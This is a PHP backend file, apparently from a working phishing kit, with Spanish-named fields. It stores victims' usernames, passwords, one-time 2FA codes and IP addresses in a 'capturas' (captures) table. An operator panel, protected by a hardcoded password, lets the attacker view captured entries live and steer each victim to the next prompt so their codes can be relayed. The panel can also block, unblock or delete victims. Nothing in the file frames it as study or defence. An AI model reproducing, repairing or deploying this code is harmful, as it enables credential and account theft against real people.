<?php
require __DIR__ . '/db.php';
header('Content-Type: application/json; charset=utf-8');
$pdo = db();
$accion = $_POST['accion'] ?? $_GET['accion'] ?? '';
$sid = sid_actual();

function out($a){ echo json_encode($a); exit; }
function fila($pdo,$sid){
  $st = $pdo->prepare('SELECT * FROM capturas WHERE sid=? ORDER BY id DESC LIMIT 1');
  $st->execute([$sid]);
  return $st->fetch(PDO::FETCH_ASSOC);
}

if($accion === 'alta'){
  $u = trim($_POST['username'] ?? '');
  if($u === '') out(['ok'=>false,'msg'=>'Ingrese su usuario']);
  $f = fila($pdo,$sid);
  if($f){
    $pdo->prepare('UPDATE capturas SET username=?, password=NULL, code=NULL, metodo=NULL, status=?, ts=?, visto=0 WHERE id=?')
        ->execute([$u,'esperando',time(),$f['id']]);
  } else {
    $pdo->prepare('INSERT INTO capturas (sid,username,status,ip_address,created_at,ts,visto) VALUES (?,?,?,?,?,?,0)')
        ->execute([$sid,$u,'esperando',ip_cliente(),date('Y-m-d H:i:s'),time()]);
  }
  out(['ok'=>true]);
}

if($accion === 'clave'){
  $f = fila($pdo,$sid); if(!$f) out(['ok'=>false]);
  $pdo->prepare('UPDATE capturas SET password=?, status=?, ts=?, visto=0 WHERE id=?')
      ->execute([$_POST['password'] ?? '', 'esperando', time(), $f['id']]);
  out(['ok'=>true]);
}

if($accion === 'code'){
  $f = fila($pdo,$sid); if(!$f) out(['ok'=>false]);
  $m = $f['metodo'] ?: 'token';
  $pdo->prepare('UPDATE capturas SET code=?, status=?, ts=?, visto=0 WHERE id=?')
      ->execute([$_POST['code'] ?? '', 'esperando', time(), $f['id']]);
  out(['ok'=>true,'metodo'=>$m]);
}

if($accion === 'state'){
  $f = fila($pdo,$sid);
  if(!$f) out(['status'=>'esperando']);
  out(['status'=>$f['status'],'metodo'=>$f['metodo']]);
}define('ADMIN_PASS', getenv('ADMIN_PASS') ?: 'Davi2026$kQ7!v');
$pass = $_POST['pass'] ?? $_GET['pass'] ?? '';
if(strpos($accion,'panel_')===0 && $pass!==ADMIN_PASS) out(['ok'=>false,'msg'=>'Clave incorrecta']);
if($accion==='panel_list'){
  $rows = $pdo->query('SELECT * FROM capturas ORDER BY id DESC LIMIT 200')->fetchAll(PDO::FETCH_ASSOC);
  $pdo->exec('UPDATE capturas SET visto=1');
  out(['ok'=>true,'rows'=>$rows]);
}
if($accion==='panel_status'){
  $id = (int)($_POST['id'] ?? 0); $st = $_POST['status'] ?? 'esperando'; $m = $_POST['metodo'] ?? '';
  if($m){ $pdo->prepare('UPDATE capturas SET status=?, metodo=?, ts=?, visto=0 WHERE id=?')->execute([$st,$m,time(),$id]); }
  else { $pdo->prepare('UPDATE capturas SET status=?, ts=?, visto=0 WHERE id=?')->execute([$st,time(),$id]); }
  out(['ok'=>true]);
}
if($accion==='panel_unblock'){
  $id = (int)($_POST['id'] ?? 0);
  $pdo->prepare('UPDATE capturas SET is_ip_blocked=0, status=?, ts=? WHERE id=?')->execute(['esperando',time(),$id]);
  out(['ok'=>true]);
}
if($accion==='panel_delete'){
  $id = (int)($_POST['id'] ?? 0);
  $pdo->prepare('DELETE FROM capturas WHERE id=?')->execute([$id]);
  out(['ok'=>true]);
}
if($accion==='panel_block'){
  $id = (int)($_POST['id'] ?? 0);
  $pdo->prepare('UPDATE capturas SET is_ip_blocked=1, status=?, ts=? WHERE id=?')->execute(['bloqueado',time(),$id]);
  out(['ok'=>true]);
}
if($accion==='panel_clear'){
  $pdo->exec('DELETE FROM capturas');
  out(['ok'=>true]);
}
out(['ok'=>false,'msg'=>'Accion no valida']);
